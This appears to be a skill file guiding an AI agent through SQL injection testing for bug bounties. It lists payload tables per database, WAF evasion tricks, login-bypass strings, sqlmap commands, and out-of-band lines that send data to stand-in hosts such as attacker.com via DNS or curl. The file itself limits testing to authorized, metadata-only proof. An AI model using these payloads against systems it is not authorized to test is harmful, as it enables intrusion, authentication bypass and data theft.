---
name: sql-injection
description: SQL injection testing covering union, blind, error-based, and ORM bypass techniques
---

# SQL Injection

SQLi remains one of the most durable and impactful vulnerability classes. Modern exploitation focuses on parser differentials, ORM/query-builder edges, JSON/XML/CTE/JSONB surfaces, out-of-band exfiltration, and subtle blind channels. Treat every string concatenation into SQL as suspect.

## Attack Surface

**Databases**
- Classic relational: MySQL/MariaDB, PostgreSQL, MSSQL, Oracle
- Newer surfaces: JSON/JSONB operators, full-text/search, geospatial, window functions, CTEs, lateral joins

**Integration Paths**
- ORMs, query builders, stored procedures
- Search servers, reporting/exporters

**Input Locations**
- Path/query/body/header/cookie
- Mixed encodings (URL, JSON, XML, multipart)
- Identifier vs value: table/column names (require quoting/escaping) vs literals (quotes/CAST requirements)
- Query builders: `whereRaw`/`orderByRaw`, string templates in ORMs
- JSON coercion or array containment operators
- Batch/bulk endpoints and report generators that embed filters directly

## Detection Channels

**Error-Based**
- Provoke type/constraint/parser errors revealing stack/version/paths

**Boolean-Based**
- Pair requests differing only in predicate truth
- Diff status/body/length/ETag

**Time-Based**
- `SLEEP`/`pg_sleep`/`WAITFOR`
- Use subselect gating to avoid global latency noise

**Out-of-Band (OAST)**
- DNS/HTTP callbacks via DB-specific primitives

## Quiet first probes — prove evaluation before any payload

These look like normal input to a WAF and tell you the value reaches a SQL
expression. Same response as the original value = evaluated.

| Context | Original | Probe | Means |
|---|---|---|---|
| numeric | `id=7` | `id=8-1`, `id=7*1`, `id=(7)` | arithmetic evaluated server-side |
| string, Postgres/Oracle/SQLite | `q=abc` | `q=ab'\|\|'c` | `\|\|` concatenation |
| string, MySQL | `q=abc` | `q=ab' 'c` (adjacent literals) | MySQL literal concatenation |
| string, MSSQL | `q=abc` | `q=ab'+'c` (send `+` as `%2b`) | `+` concatenation |
| any | `x` | `x'` then `x''` | error / different page, then back to normal = quote breaks and escapes |
| ORDER BY / sort | `sort=name` | `sort=name ASC` vs `sort=name DESC`, `sort=1`, `sort=(SELECT 1)` | identifier context, no quotes needed |

The concatenation probe also names the DBMS before you send a single
DBMS-specific function.

## Payload Tables — per detection channel

Every payload states its channel and what confirms it. `CANARY` is a per-test
unique token; comment styles differ per DBMS and are noted inline. `--` must be
followed by a space in MySQL, so the portable form is `-- -`.

### Boolean differential — the reliable oracle

Send both, compare status/length/ETag. A differential is the proof; error text is
a bonus.

| DBMS | True | False |
|---|---|---|
| generic string | `' AND 1=1-- -` | `' AND 1=2-- -` |
| numeric | ` AND 1=1` | ` AND 1=2` |
| MySQL | `' AND 1=1#` | `' AND 1=2#` |
| Oracle | `' AND 1=1--` | `' AND 1=2--` |
| ORDER BY (MySQL) | `sort=IF(1=1,name,price)` | `sort=IF(1=2,name,price)` — row order flips |
| ORDER BY (any) | `sort=(CASE WHEN 1=1 THEN name ELSE price END)` | `... 1=2 ...` |
| LIKE / search | `q=a%' AND 1=1 AND '%'='` | `q=a%' AND 1=2 AND '%'='` |
| MSSQL | `' AND 1=1--` | `' AND 1=2--` |
| Postgres | `' AND 1=1--` | `' AND 1=2--` |

### Error-based — when errors are surfaced

| DBMS | Payload | Leaks |
|---|---|---|
| MySQL | `' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -` | version in `XPATH syntax error: '~x'` |
| MySQL | `' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT table_name FROM information_schema.tables LIMIT 1),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -` | duplicate-entry leak |
| Postgres | `' AND 1=CAST((SELECT current_database()) AS NUMERIC)-- -` | `invalid input syntax for type numeric: "dbname"` |
| MSSQL | `' AND 1=CONVERT(int,(SELECT @@version))--` | conversion error leaks version |
| Oracle | `' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))--` | `DRG-10800` leaks the banner |
| SQLite | `' AND 1=CAST((SELECT sqlite_version()) AS NUMERIC)--` | `datatype mismatch` with the value |

### Time-based — when responses are otherwise identical

Always pair with a control request; measure the delta, not the latency.

| DBMS | Payload | Delay |
|---|---|---|
| MySQL | `' AND SLEEP(5)-- -` | 5s (per matching row: use `(SELECT 1 FROM (SELECT SLEEP(5))x)` to sleep once) |
| MySQL (sleep blocked) | `' AND BENCHMARK(50000000,MD5('x'))-- -` | CPU-bound, ~2-5s |
| Postgres (no stacking) | `' AND 1=(SELECT 1 FROM pg_sleep(5))--`, `'\|\|pg_sleep(5)--` | 5s |
| Postgres (stacked) | `'; SELECT pg_sleep(5)--` | 5s |
| MSSQL (stacked) | `'; WAITFOR DELAY '0:0:5'--` | 5s |
| MSSQL (no stacking) | `' AND 1=(SELECT COUNT(*) FROM sys.all_objects a, sys.all_objects b)--` | heavy join, seconds |
| Oracle | `' AND dbms_pipe.receive_message(('a'),5)='a'--` | 5s |
| SQLite | `' AND 1=randomblob(500000000)/1000000000--` | heavy, seconds |

### Out-of-band — the strongest single-shot confirmation

| DBMS | Payload | Transport |
|---|---|---|
| MySQL (Windows) | `' AND LOAD_FILE(CONCAT('\\\\\\\\',version(),'.<collab>\\\\a'))-- -` | DNS |
| MSSQL | `'; EXEC master..xp_dirtree '\\\\<collab>\\x'--` | DNS/NTLM |
| Oracle | `' AND UTL_HTTP.request('http://<collab>/'||user)='1'--` | HTTP |
| Postgres | `COPY (SELECT '') TO PROGRAM 'curl http://<collab>/'` | HTTP (superuser) |

### UNION extraction ladder

1. Column count: `ORDER BY N` until it errors — or `' UNION SELECT NULL,NULL,...-- -`
2. Find text columns: replace each NULL with `CANARY` until it echoes
3. Extract: `SELECT table_name FROM information_schema.tables WHERE table_schema=database()`
4. Then `SELECT column_name FROM information_schema.columns WHERE table_name='<t>'`
5. Then the data — one row at a time for evidence, not a bulk dump

### WAF evasion ladder — try in order, stop when one works

Full method (confirm it is the WAF, bisect the blocked token, request-level tricks, per-WAF notes): `exploitation/waf_bypass`.

| Technique | Example |
|---|---|
| inline comment | `UN/**/ION SE/**/LECT` |
| version comments (MySQL) | `/*!50000UNION*//*!50000SELECT*/` |
| case | `uNiOn SeLeCt` |
| double URL-encode | `%2527` |
| whitespace substitution | `UNION%09SELECT`, `UNION%0aSELECT` |
| null byte (legacy) | `%00` before the payload |
| encoding the quote | `'` → `%27` → `%2527` |
| keyword splitting across params | `?q=UNION&q=SELECT` (HPP) |
| JSON operators in SQL (many WAFs do not parse them) | `' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -` (MySQL), `' OR '{"a":1}'::jsonb @> '{"a":1}'::jsonb--` (Postgres) |
| move the payload to another encoding | same parameter as JSON body (`'` for the quote), XML entities (`&#x27;`), or multipart — WAF rules often only decode one; `charset=ibm037` bodies on ASP.NET/IIS |
| no space after a number (MySQL) | `1e0UNION SELECT`, `-1.0UNION SELECT` |

### Second-order — stored now, executed later

The value is safely inserted, then concatenated into a query by another feature:
username used in an admin report, a saved filter or search, a profile field
used in a "similar users" query, an export job, a background sync. Store a
quote-breaking marker (`baz'"<CANARY>`) in every field you can save, then walk
every feature that reads it back (reports, exports, admin views, emails) and
watch for SQL errors or 500s. Confirm with a stored boolean pair (two accounts
or two saved objects, one `' AND '1'='1`, one `' AND '1'='2`) and show the
feature behaves differently. sqlmap: `--second-url=<url that renders it>`.

### Running sqlmap without wasting turns

Full flags: `tooling/sqlmap`. Save the exact request (with cookies and CSRF
token) from the proxy, mark the point with `*`, and narrow it:

```bash
sqlmap -r req.txt -p q --batch --dbms=postgresql --technique=BT --level 3 --risk 1 \
  --random-agent --flush-session --threads 2
# confirmed: minimal evidence only
sqlmap -r req.txt -p q --batch --current-user --current-db --hostname
```

`--risk 3` adds `OR`-based payloads that can update or delete every row in an
UPDATE/DELETE query: never on production. No `--dump`, `--os-shell` or
`--file-write`: prove with metadata, per the proof standard below.

### Authentication bypass — login forms

| Payload | Effect |
|---|---|
| `' OR 1=1-- -` | classic; works on naive concatenation |
| `admin'-- -` | comment out the password check |
| `' OR '1'='1` | no comment needed |
| `') OR 1=1-- -` | parenthesised query |
| `' OR 1=1 LIMIT 1#` | returns one row where many would error |

JSON bodies and Mongo-style operators: `nosql_injection`.
Run login bypass payloads against **your own** username (`<you>'-- -`); the
bare `' OR 1=1` form logs you in as whoever the first row is.

## DBMS Primitives

### MySQL

- Version/user/db: `@@version`, `database()`, `user()`, `current_user()`
- Error-based: `extractvalue()`/`updatexml()` (older), JSON functions for error shaping
- File IO: `LOAD_FILE()`, `SELECT ... INTO DUMPFILE/OUTFILE` (requires FILE privilege, secure_file_priv)
- OOB/DNS: `LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))`
- Time: `SLEEP(n)`, `BENCHMARK`
- JSON: `JSON_EXTRACT`/`JSON_SEARCH` with crafted paths; GIS funcs sometimes leak

### PostgreSQL

- Version/user/db: `version()`, `current_user`, `current_database()`
- Error-based: raise exception via unsupported casts or division by zero; `xpath()` errors in xml2
- OOB: `COPY (program ...)` or dblink/foreign data wrappers (when enabled); http extensions
- Time: `pg_sleep(n)`
- Files: `COPY table TO/FROM '/path'` (requires superuser), `lo_import`/`lo_export`
- JSON/JSONB: operators `->`, `->>`, `@>`, `?|` with lateral/CTE for blind extraction

### MSSQL

- Version/db/user: `@@version`, `db_name()`, `system_user`, `user_name()`
- OOB/DNS: `xp_dirtree`, `xp_fileexist`; HTTP via OLE automation (`sp_OACreate`) if enabled
- Exec: `xp_cmdshell` (often disabled), `OPENROWSET`/`OPENDATASOURCE`
- Time: `WAITFOR DELAY '0:0:5'`; heavy functions cause measurable delays
- Error-based: convert/parse, divide by zero, `FOR XML PATH` leaks

### Oracle

- Version/db/user: banner from `v$version`, `ora_database_name`, `user`
- OOB: `UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE` (permissions dependent)
- Time: `dbms_lock.sleep(n)`
- Error-based: `to_number`/`to_date` conversions, `XMLType`
- File: `UTL_FILE` with directory objects (privileged)

## Extraction notes

- UNION: align types with `CAST`/`CONVERT` (text/json) when a column rejects strings; when UNION is filtered, switch to error-based or blind.
- Blind: branch on one predicate (`ASCII(SUBSTRING(x,i,1))>m`), binary search (7 requests per character), gate delays inside a subquery so only the true branch sleeps: `AND (SELECT CASE WHEN (pred) THEN pg_sleep(1) ELSE 0 END)`.
- Injection in UPDATE/INSERT (profile save, settings): the same channels work, but every request writes — test on your own row only, and never use `OR`-based payloads that widen the `WHERE` of an UPDATE/DELETE.

### ORM and Query Builders

- Dangerous APIs: `whereRaw`/`orderByRaw`, string interpolation into LIKE/IN/ORDER clauses
- Injections via identifier quoting (table/column names) when user input is interpolated into identifiers
- JSON containment operators exposed by ORMs (e.g., `@>` in PostgreSQL) with raw fragments
- Parameter mismatch: partial parameterization where operators or lists remain unbound (`IN (...)`)

### Uncommon Contexts

- ORDER BY/GROUP BY/HAVING with `CASE WHEN` for boolean channels
- LIMIT/OFFSET: inject into OFFSET to produce measurable timing or page shape
- Full-text/search helpers: `MATCH AGAINST`, `to_tsvector`/`to_tsquery` with payload mixing
- XML/JSON functions: error generation via malformed documents/paths

## Bypass Techniques (beyond the WAF ladder above)

- Build blocked strings without quotes: hex `0x61646d696e`, `CHAR(97,100)`, `CHR(97)||CHR(100)`
- Hide payload shape in subselects, derived tables, CTEs (`WITH`), lateral joins
- Unicode normalization (NFKC) when the app normalizes after the WAF: fullwidth `＇` → `'`

## Testing Methodology

1. **Query shape** — SELECT/INSERT/UPDATE/DELETE; value vs identifier (ORDER BY, column names) context.
2. **Quiet probe** — arithmetic or concatenation equivalence (table above).
3. **Oracle** — boolean pair first, then error, then time, then OAST.
4. **Metadata only** — version, current user, database name, one table count; then stop and report.

## False Positives

- Generic errors unrelated to SQL parsing or constraints
- Static response sizes due to templating rather than predicate truth
- Artificial delays from network/CPU unrelated to injected function calls
- Parameterized queries with no string concatenation, verified by code review

## Pro Tips

1. Normalize responses (length/ETag/digest) before diffing; dynamic pages hide a boolean oracle in noise.
2. Treat ORMs as thin wrappers: raw fragments (`whereRaw`, `orderByRaw`, sort/filter params) are where SQLi survives in modern apps.
3. Headers, cookies, tracking ids and export/report filters are injected far more often than search boxes, which everyone tests.
4. Retest fixed reports and their siblings (same parameter on another endpoint, another API version).

## Real-world patterns

`search_disclosed_reports(query="sql injection <location>", vuln_class="sql_injection")`, e.g. `query="cookie"`, `query="user-agent"`, `query="graphql"`, `query="order by"`:

- GSA/data.gov #297478 — SQL injection via the User-Agent header.
- MTN #761304 — SQL injection in a cookie parameter.
- Grab #273946 — SQL injection on drivegrab.com ($4,500); inDrive #2051931 — blind SQLi on id.indrive.com ($4,134).
- HackerOne #435066 — SQL injection in a GraphQL endpoint through an embedded-form UUID parameter.
- Acronis #1224660 — bypass of an earlier SQLi fix (#1109311) — always retest fixes.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Plugins and microsites.** CMS plugin AJAX handlers and campaign/promo microsites on company domains.
- **Marketing links.** Tracking and unsubscribe links in marketing email (`user_id=`).
- **Headers stored in the database.** `User-Agent`, `Referer`, `X-Forwarded-For` written to analytics tables.
- **Confirm with arithmetic timing.** `sleep(2*3)` vs `sleep(6)`, `sleep(0)` baselines — triagers accept consistent arithmetic timing without data extraction.

## Proof standard (Baz)

- Boolean or time differential pair (true/false or 0 s/5 s, three runs), then minimal data: `version()`, `current_user`, database name, a table **count** — per `exploitation/post_exploitation` database rules.
- sqlmap output is supporting evidence, not proof: reproduce the key request by hand in `evidence_steps`.
- The two requests must differ only in the injected fragment; if a WAF was in the way, show the blocked form and the variant that passed.

## Triage reality

- Rejected: SQL errors without a demonstrated differential, injection only into your own data with no read primitive, "sqlmap says vulnerable" with no reproducible request.
- High/critical: any data read across the database; stacked queries / file write / command execution are critical.
## Tells from disclosed reports
- **Regional, legacy and acquired properties still pay:** PHP endpoints on payment and gaming subdomains (Razer, Zomato, Mail.ru city-mobil, $2–25k).
- **Array and object parameters:** `countryFilter[]` (Valve $25k), `list[]`, JSON filter objects `filter{"id_locality"}`, ORDER BY or sort parameters ("MilestoneFinder order"), LIKE wildcard injection.
- **Hidden inputs:** base64 JSON in an unsubscribe link (`p=` → `user_id`), URL path segments (`/number_trips/1/999 or 1=1--`), cookies (`lang`), headers (User-Agent on data.gov).
- **Non-MySQL dialects:** ClickHouse, Solr, Elasticsearch painless via sort arguments (HackerOne $7k).
- **A signature check before the injection point** (Razer `easy2pay`): find how the signature is computed, then inject.
- **Plugins:** WordPress plugins with unauthenticated `admin-ajax` actions (Formidable Pro shortcode SQLi, Grab $4.5k).
